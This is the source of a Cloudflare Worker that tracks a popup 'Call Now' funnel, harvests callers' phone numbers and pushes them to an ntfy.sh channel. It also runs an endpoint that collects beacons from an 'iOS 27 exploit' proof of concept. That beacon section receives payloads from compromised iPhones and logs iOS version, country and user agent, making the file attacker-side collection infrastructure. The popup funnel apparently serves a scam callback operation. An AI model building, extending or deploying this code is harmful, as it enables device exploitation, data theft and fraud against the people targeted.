/* HK tracker — food popup funnel analytics (popup assigned / shown / Call Now clicked)
   Events stored as KV keys: ev|<date>|<time>|<event>|<variant>|<device>|<source>|<page>|<rand>
   GET /track?e=popup_shown&v=peacock-charge&d=iphone&s=fb&p=soups.html
   GET /stats?k=<key>&days=7
*/
const STATS_KEY = 'hk-stats-7k2';
const TTL = 60 * 60 * 24 * 90; // 90 days

const CORS = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'GET,POST,OPTIONS',
  'Access-Control-Allow-Headers': 'Content-Type',
  'Cache-Control': 'no-store'
};
const EVENTS = ['assign', 'popup_shown', 'call_click', 'lead_submit', 'sms_click', 'tap_call', 'dialer_open'];

function clean(s, max, re) {
  s = String(s || '').toLowerCase().slice(0, max);
  return re.test(s) ? s : '-';
}

function json(obj, status = 200) {
  return new Response(JSON.stringify(obj), { status, headers: { 'Content-Type': 'application/json', ...CORS } });
}

async function track(url) {
  const q = url.searchParams;
  const e = clean(q.get('e'), 20, /^[a-z_]{2,20}$/);
  if (!EVENTS.includes(e)) return json({ ok: false, err: 'bad event' }, 400);
  const v = clean(q.get('v'), 28, /^[a-z0-9-]{1,28}$/);
  const d = clean(q.get('d'), 12, /^[a-z]{2,12}$/);
  const s = clean(q.get('s'), 16, /^[a-z0-9_-]{1,16}$/);
  const p = clean(q.get('p'), 48, /^[a-z0-9._\/-]{1,48}$/);
  const l = clean(q.get('l') || '-', 24, /^[a-z0-9 .'\-]{1,24}$/);
  const now = new Date();
  const iso = now.toISOString();
  const day = iso.slice(0, 10);
  const hms = iso.slice(11, 19).replace(/:/g, '');
  const rand = Math.random().toString(36).slice(2, 6);
  const key = ['ev', day, hms, e, v, d, s, p, l, rand].join('|');
  await KV.put(key, '1', { expirationTtl: TTL });
  return json({ ok: true });
}

async function stats(url) {
  if (url.searchParams.get('k') !== STATS_KEY) return json({ ok: false, err: 'forbidden' }, 403);
  const hoursRaw = parseFloat(url.searchParams.get('hours') || '');
  const useHours = isFinite(hoursRaw) && hoursRaw > 0;
  const yday = url.searchParams.get('range') === 'yesterday' || url.searchParams.get('yday') === '1';
  const days = Math.min(60, Math.max(1, parseInt(url.searchParams.get('days') || '7', 10)));
  const nowMs = Date.now();
  const ydayStr = new Date(nowMs - 86400000).toISOString().slice(0, 10);
  const cutoff = useHours ? nowMs - hoursRaw * 3600000 : 0;
  const start = yday ? ydayStr : (useHours ? new Date(cutoff).toISOString() : new Date(nowMs - (days - 1) * 86400000).toISOString().slice(0, 10));
  const out = { days, hours: useHours ? hoursRaw : undefined, range: yday ? 'yesterday' : undefined, since: start, total: 0, byDay: {}, byEvent: {}, variants: {}, devices: {}, sources: {}, pages: {}, locations: {}, calls: { total: 0, byVariant: {}, byDevice: {}, byPage: {}, byLocation: {}, byCombo: {} }, sms: { total: 0, byVariant: {} }, tap: { total: 0 }, dialer: { total: 0 }, shown: { total: 0, byVariant: {}, byDevice: {}, byLocation: {} } };
  let cursor;
  let scanned = 0;
  do {
    const r = await KV.list({ prefix: 'ev|', cursor, limit: 1000 });
    for (const k of r.keys) {
      const parts = k.name.split('|');
      // ev|date|time|event|variant|device|source|page|rand
      if (parts.length < 9) continue;
      const [, day, tm, e, v, d, s, p] = parts;
      const loc = parts.length >= 10 ? parts[8] : '-';
      if (yday) { if (day !== ydayStr) continue; }
      else if (useHours) {
        const ts = Date.parse(day + 'T' + tm.slice(0, 2) + ':' + tm.slice(2, 4) + ':' + tm.slice(4, 6) + 'Z');
        if (!(ts >= cutoff)) continue;
      } else if (day < start) continue;
      scanned++;
      out.total++;
      out.byDay[day] = out.byDay[day] || {};
      out.byDay[day][e] = (out.byDay[day][e] || 0) + 1;
      out.byEvent[e] = (out.byEvent[e] || 0) + 1;
      if (e === 'assign' || e === 'popup_shown') {
        out.variants[v] = (out.variants[v] || 0) + 1;
      }
      if (e === 'popup_shown') {
        out.shown.total++;
        out.shown.byVariant[v] = (out.shown.byVariant[v] || 0) + 1;
        out.shown.byDevice[d] = (out.shown.byDevice[d] || 0) + 1;
        out.shown.byLocation[loc] = (out.shown.byLocation[loc] || 0) + 1;
      }
      if (e === 'call_click' || e === 'lead_submit') {
        out.calls.total++;
        out.calls.byVariant[v] = (out.calls.byVariant[v] || 0) + 1;
        out.calls.byDevice[d] = (out.calls.byDevice[d] || 0) + 1;
        out.calls.byPage[p] = (out.calls.byPage[p] || 0) + 1;
        out.calls.byLocation[loc] = (out.calls.byLocation[loc] || 0) + 1;
        var combo = v + '  ·  ' + (loc === '-' ? 'unknown' : loc);
        out.calls.byCombo[combo] = (out.calls.byCombo[combo] || 0) + 1;
      }
      if (e === 'sms_click') { out.sms.total++; out.sms.byVariant[v] = (out.sms.byVariant[v] || 0) + 1; }
      if (e === 'tap_call') { out.tap.total++; }
      if (e === 'dialer_open') { out.dialer.total++; }
      out.devices[d] = (out.devices[d] || 0) + 1;
      out.sources[s] = (out.sources[s] || 0) + 1;
      out.pages[p] = (out.pages[p] || 0) + 1;
      out.locations[loc] = (out.locations[loc] || 0) + 1;
    }
    cursor = r.list_complete ? undefined : r.cursor;
    if (scanned > 20000) break;
  } while (cursor);
  return json({ ok: true, ...out });
}

function cleanPhone(s) {
  const p = String(s || '').replace(/[^0-9+]/g, '').slice(0, 18);
  const d = p.replace(/[^0-9]/g, '');
  return d.length >= 8 && d.length <= 15 ? p : '';
}

/* POST/GET /lead?phone=...+...&v=variant&c=city&l=lang&p=page -> KV me save + ntfy push (server side, no Origin block) */
async function lead(url) {
  const q = url.searchParams;
  const phone = cleanPhone(q.get('phone'));
  if (!phone) return json({ ok: false, err: 'bad phone' }, 400);
  const v = clean(q.get('v') || '-', 28, /^[a-z0-9-]{1,28}$/);
  const city = clean(q.get('c') || '-', 24, /^[a-z0-9 .'\-]{1,24}$/);
  const lang = clean(q.get('l') || '-', 12, /^[a-z0-9-]{1,12}$/);
  const page = clean(q.get('p') || '-', 48, /^[a-z0-9._\/-]{1,48}$/);
  const now = Date.now();
  const key = 'lead|' + now + '|' + Math.random().toString(36).slice(2, 6);
  const rec = { phone, variant: v, city, lang, page, ts: new Date(now).toISOString() };
  try { await KV.put(key, JSON.stringify(rec), { expirationTtl: 60 * 60 * 24 * 60 }); } catch (e) {}
  try {
    const text = phone + '  |  ' + v + '  |  ' + city + '  |  ' + lang + '  |  ' + page;
    const r = await fetch('https://ntfy.sh/hl-leads-7k2fq9', {
      method: 'POST',
      headers: { 'Title': 'New callback lead', 'Tags': 'telephone_receiver', 'Content-Type': 'text/plain' },
      body: text
    });
    rec.pushed = r.status;
  } catch (e) { rec.pushed = 'err'; }
  return json({ ok: true, lead: rec });
}

/* GET /leads?k=... -> latest callback numbers */
async function leads(url) {
  if (url.searchParams.get('k') !== STATS_KEY) return json({ ok: false, err: 'forbidden' }, 403);
  const out = [];
  let cursor;
  do {
    const r = await KV.list({ prefix: 'lead|', cursor, limit: 200 });
    for (const k of r.keys) {
      try {
        const val = await KV.get(k.name);
        if (val) out.push(JSON.parse(val));
      } catch (e) {}
    }
    cursor = r.list_complete ? undefined : r.cursor;
  } while (cursor && out.length < 300);
  out.sort((a, b) => (a.ts < b.ts ? 1 : -1));
  return json({ ok: true, count: out.length, leads: out.slice(0, 100) });
}

/* ===== iOS 27 exploit beacons (dating/x — sl0pra1n / d0wnp0ur PoC) =====
   GET/POST /beacon/<tag>?<payload>   (Image GET ya navigator.sendBeacon)
   KV key: bo|<day>|<hms>|<ios ver>|<tag>|<rand>   value: JSON {p:payload, c:country, ua} */
function beaconTag(raw) {
  let t = '';
  try { t = decodeURIComponent(raw); } catch (e) { t = raw; }
  t = String(t || '').replace(/[^A-Za-z0-9_\/.:-]/g, '').slice(0, 40);
  return t || '-';
}
function iosVerFromUA(ua) {
  const s = String(ua || '');
  const m = /(?:CPU (?:iPhone )?OS|iPhone OS)\s+(\d+)[_.](\d+)(?:[_.](\d+))?/.exec(s);
  if (m) return m[1] + '.' + m[2] + (m[3] ? '.' + m[3] : '');
  const v = /Version\/(\d+)\.(\d+)(?:\.(\d+))?/.exec(s);
  return v ? (v[1] + '.' + v[2] + (v[3] ? '.' + v[3] : '')) : '-';
}
const PIXEL_GIF = Uint8Array.from(atob('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'), c => c.charCodeAt(0));

async function beacon(url, req) {
  const tag = beaconTag(url.pathname.slice('/beacon/'.length));
  let payload = '';
  try { payload = decodeURIComponent((url.search || '').slice(1)); } catch (e) { payload = (url.search || '').slice(1); }
  payload = String(payload || '').slice(0, 1200);
  const iso = new Date().toISOString();
  const day = iso.slice(0, 10);
  const hms = iso.slice(11, 19).replace(/:/g, '');
  const ver = iosVerFromUA(req.headers.get('User-Agent'));
  const key = ['bo', day, hms, ver, tag, Math.random().toString(36).slice(2, 6)].join('|');
  try {
    await KV.put(key, JSON.stringify({
      p: payload,
      c: (req.cf && req.cf.country) || '-',
      ua: String(req.headers.get('User-Agent') || '').slice(0, 200)
    }), { expirationTtl: 60 * 60 * 24 * 30 });
  } catch (e) {}
  if (req.method === 'POST') return new Response(null, { status: 204, headers: CORS });
  return new Response(PIXEL_GIF, { status: 200, headers: { ...CORS, 'Content-Type': 'image/gif', 'Cache-Control': 'no-store' } });
}

/* GET /beacons?k=<key>&hours=24 -> iOS 27 exploit beacon summary */
async function beacons(url) {
  if (url.searchParams.get('k') !== STATS_KEY) return json({ ok: false, err: 'forbidden' }, 403);
  const hoursRaw = parseFloat(url.searchParams.get('hours') || '');
  const useHours = isFinite(hoursRaw) && hoursRaw > 0;
  const cutoff = useHours ? Date.now() - hoursRaw * 3600000 : 0;
  const out = { hours: useHours ? hoursRaw : undefined, total: 0, byTag: {}, byVer: {}, byDay: {}, recent: [] };
  const rows = [];
  let cursor;
  do {
    const r = await KV.list({ prefix: 'bo|', cursor, limit: 1000 });
    for (const k of r.keys) {
      const parts = k.name.split('|');           // bo|day|hms|ver|tag|rand
      if (parts.length < 6) continue;
      const [, day, hms, ver, tag] = parts;
      if (useHours) {
        const ts = Date.parse(day + 'T' + hms.slice(0, 2) + ':' + hms.slice(2, 4) + ':' + hms.slice(4, 6) + 'Z');
        if (!(ts >= cutoff)) continue;
      }
      out.total++;
      out.byTag[tag] = (out.byTag[tag] || 0) + 1;
      out.byVer[ver] = (out.byVer[ver] || 0) + 1;
      out.byDay[day] = (out.byDay[day] || 0) + 1;
      if (rows.length < 80) rows.push({ key: k.name, day, hms, ver, tag });
    }
    cursor = r.list_complete ? undefined : r.cursor;
  } while (cursor && out.total < 20000);
  rows.sort((a, b) => (a.key < b.key ? 1 : -1));
  for (const rr of rows.slice(0, 30)) {
    let p = '';
    try {
      const v = await KV.get(rr.key);
      if (v) p = String((JSON.parse(v) || {}).p || '').slice(0, 180);
    } catch (e) {}
    out.recent.push({ t: rr.day + ' ' + rr.hms, v: rr.ver, tag: rr.tag, p });
  }
  return json({ ok: true, ...out });
}

addEventListener('fetch', event => {
  const req = event.request;
  if (req.method === 'OPTIONS') return event.respondWith(new Response(null, { status: 204, headers: CORS }));
  const url = new URL(req.url);
  if (url.pathname.startsWith('/beacon/')) return event.respondWith(beacon(url, req));
  if (url.pathname === '/beacons') return event.respondWith(beacons(url));
  if (url.pathname === '/track') return event.respondWith(track(url));
  if (url.pathname === '/stats') return event.respondWith(stats(url));
  if (url.pathname === '/lead') return event.respondWith(lead(url));
  if (url.pathname === '/leads') return event.respondWith(leads(url));
  return event.respondWith(json({ ok: true, service: 'hk-track' }));
});
